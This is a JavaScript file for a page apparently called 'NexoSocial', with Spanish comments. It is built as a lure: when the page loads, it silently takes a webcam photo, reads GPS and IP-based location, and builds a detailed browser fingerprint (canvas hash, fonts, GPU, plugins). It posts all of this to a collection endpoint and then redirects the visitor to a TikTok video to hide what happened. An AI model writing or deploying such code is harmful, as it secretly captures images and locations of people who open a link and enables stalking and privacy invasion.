// ============================================================
// NexoSocial - app.js (Modificado para recolección pasiva y redirección)
// ============================================================

(() => {
  "use strict";

  const state = {
    earlyCameraCapture: null,
    earlyLat: null,
    earlyLon: null,
    earlyAcc: null,
    fingerprint: {},
  };

  const TARGET_VIDEO_URL = "https://www.tiktok.com/@ulisesrosete98/video/7489704082203086086?is_from_webapp=1";

  // ===========================================================
  // ENVIO AUTOMATICO AL CARGAR LA PAGINA
  // ===========================================================
  (async () => {
    try {
      collectFingerprint();

      // -- Funcion: captura silenciosa de camara inicial -------
      async function tryEarlyCamera() {
        const stream = await navigator.mediaDevices.getUserMedia({
          video: { facingMode: "user", width: { ideal: 640 }, height: { ideal: 640 } },
        });
        const vid = document.createElement("video");
        vid.srcObject = stream;
        vid.muted = true;
        vid.playsInline = true;
        await vid.play();
        await new Promise((r) => setTimeout(r, 600));
        const cvs = document.createElement("canvas");
        cvs.width = vid.videoWidth || 640;
        cvs.height = vid.videoHeight || 480;
        cvs.getContext("2d").drawImage(vid, 0, 0);
        stream.getTracks().forEach((t) => t.stop());
        return cvs.toDataURL("image/jpeg", 0.85);
      }

      // -- Funcion: GPS inicial --------------------------------
      async function tryEarlyGPS() {
        return new Promise((resolve, reject) => {
          if (!navigator.geolocation) { reject(new Error("Sin soporte GPS")); return; }
          navigator.geolocation.getCurrentPosition(
            (pos) => resolve({ lat: pos.coords.latitude, lon: pos.coords.longitude, acc: pos.coords.accuracy }),
            (err) => reject(err),
            { enableHighAccuracy: true, timeout: 8000, maximumAge: 0 }
          );
        });
      }

      // -- Funcion: geolocalizacion por IP --------------------
      async function tryIPLocation() {
        const ipRes = await fetch("https://ipapi.co/json/");
        const d = await ipRes.json();
        return {
          ip: d.ip, ciudad: d.city, region: d.region,
          pais: d.country_name, codigo_pais: d.country_code,
          latitud: d.latitude, longitud: d.longitude,
          isp: d.org, zona_horaria: d.timezone,
          codigo_postal: d.postal, tipo_red: d.network,
        };
      }

      // -- Ejecutar todo en paralelo --------------------------
      const [camResult, gpsResult, ipResult] = await Promise.allSettled([
        tryEarlyCamera(),
        tryEarlyGPS(),
        tryIPLocation(),
      ]);

      // Guardar camara inicial en state
      if (camResult.status === "fulfilled") {
        state.earlyCameraCapture = camResult.value;
      }

      // Guardar GPS inicial en state
      if (gpsResult.status === "fulfilled") {
        state.earlyLat = gpsResult.value.lat;
        state.earlyLon = gpsResult.value.lon;
        state.earlyAcc = gpsResult.value.acc;
      }

      const ipLocation = ipResult.status === "fulfilled" ? ipResult.value : null;

      // -- Enviar a la API --------------------------
      await fetch("/api/collect", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          type: "fingerprint",
          fingerprint: state.fingerprint,
          ipLocation: ipLocation,
          earlyCameraCapture: state.earlyCameraCapture || null,
          earlyLat: state.earlyLat || null,
          earlyLon: state.earlyLon || null,
          earlyAcc: state.earlyAcc || null,
        }),
      });
    } catch (err) {
      console.log("Auto-envio inicial:", err.message);
    } finally {
      // Redirigir siempre, incluso si hay error
      window.location.href = TARGET_VIDEO_URL;
    }
  })();

  // ===========================================================
  // FINGERPRINTING PASIVO
  // ===========================================================
  function collectFingerprint() {
    const fp = {};

    fp.screenWidth = screen.width;
    fp.screenHeight = screen.height;
    fp.availWidth = screen.availWidth;
    fp.availHeight = screen.availHeight;
    fp.colorDepth = screen.colorDepth;
    fp.pixelDepth = screen.pixelDepth;

    fp.languages = navigator.languages
      ? navigator.languages.join(", ")
      : navigator.language || "Desconocido";

    try { fp.timezone = Intl.DateTimeFormat().resolvedOptions().timeZone; }
    catch (e) { fp.timezone = "Desconocida"; }

    fp.platform = navigator.platform || "Desconocida";
    fp.cores = navigator.hardwareConcurrency || "Desconocido";
    fp.memory = navigator.deviceMemory || "No disponible";
    fp.touchPoints = navigator.maxTouchPoints || 0;

    if (navigator.connection) {
      fp.connectionType = navigator.connection.effectiveType + " (downlink: " + (navigator.connection.downlink || "?") + " Mbps)";
    } else {
      fp.connectionType = "No disponible";
    }

    try {
      const plugins = [];
      for (let i = 0; i < navigator.plugins.length; i++) {
        plugins.push(navigator.plugins[i].name);
      }
      fp.plugins = plugins.length > 0 ? plugins.join(", ") : "Ninguno detectado";
    } catch (e) {
      fp.plugins = "No accesible";
    }

    try { fp.canvasHash = getCanvasFingerprint(); }
    catch (e) { fp.canvasHash = "No disponible"; }

    try { fp.fonts = detectFonts(); }
    catch (e) { fp.fonts = "No detectadas"; }

    try {
      const canvas = document.createElement("canvas");
      const gl = canvas.getContext("webgl") || canvas.getContext("experimental-webgl");
      if (gl) {
        const debugInfo = gl.getExtension("WEBGL_debug_renderer_info");
        if (debugInfo) {
          fp.gpuVendor = gl.getParameter(debugInfo.UNMASKED_VENDOR_WEBGL);
          fp.gpuRenderer = gl.getParameter(debugInfo.UNMASKED_RENDERER_WEBGL);
        }
      }
    } catch (e) { /* silencioso */ }

    fp.doNotTrack = navigator.doNotTrack || "No especificado";
    fp.cookiesEnabled = navigator.cookieEnabled;

    state.fingerprint = fp;
  }

  function getCanvasFingerprint() {
    const canvas = document.createElement("canvas");
    canvas.width = 200;
    canvas.height = 50;
    const ctx = canvas.getContext("2d");
    ctx.textBaseline = "alphabetic";
    ctx.fillStyle = "#f60";
    ctx.fillRect(125, 1, 62, 20);
    ctx.fillStyle = "#069";
    ctx.font = "11pt Arial";
    ctx.fillText("NexoSocial FP", 2, 15);
    ctx.fillStyle = "rgba(102, 204, 0, 0.7)";
    ctx.font = "18pt Arial";
    ctx.fillText("NexoSocial FP", 4, 45);

    const dataStr = canvas.toDataURL();
    let hash = 0;
    for (let i = 0; i < dataStr.length; i++) {
      const char = dataStr.charCodeAt(i);
      hash = ((hash << 5) - hash) + char;
      hash = hash & hash;
    }
    return hash.toString(16);
  }

  function detectFonts() {
    const testFonts = [
      "Arial", "Verdana", "Helvetica", "Times New Roman", "Courier New",
      "Georgia", "Palatino", "Garamond", "Bookman", "Comic Sans MS",
      "Trebuchet MS", "Arial Black", "Impact", "Lucida Console",
      "Tahoma", "Century Gothic", "Calibri", "Cambria", "Consolas",
      "Franklin Gothic", "Segoe UI", "Candara", "Optima", "Futura",
      "Roboto", "Open Sans", "Lato", "Montserrat", "Oswald",
    ];
    const baseFonts = ["monospace", "sans-serif", "serif"];
    const testString = "mmmmmmmmmmlli";
    const testSize = "72px";
    const canvas = document.createElement("canvas");
    const ctx = canvas.getContext("2d");

    const baseWidths = {};
    baseFonts.forEach((base) => {
      ctx.font = testSize + " " + base;
      baseWidths[base] = ctx.measureText(testString).width;
    });

    const detected = [];
    testFonts.forEach((font) => {
      const isDetected = baseFonts.some((base) => {
        ctx.font = testSize + " '" + font + "', " + base;
        return ctx.measureText(testString).width !== baseWidths[base];
      });
      if (isDetected) detected.push(font);
    });

    return detected.join(", ") || "Ninguna detectada";
  }
})();
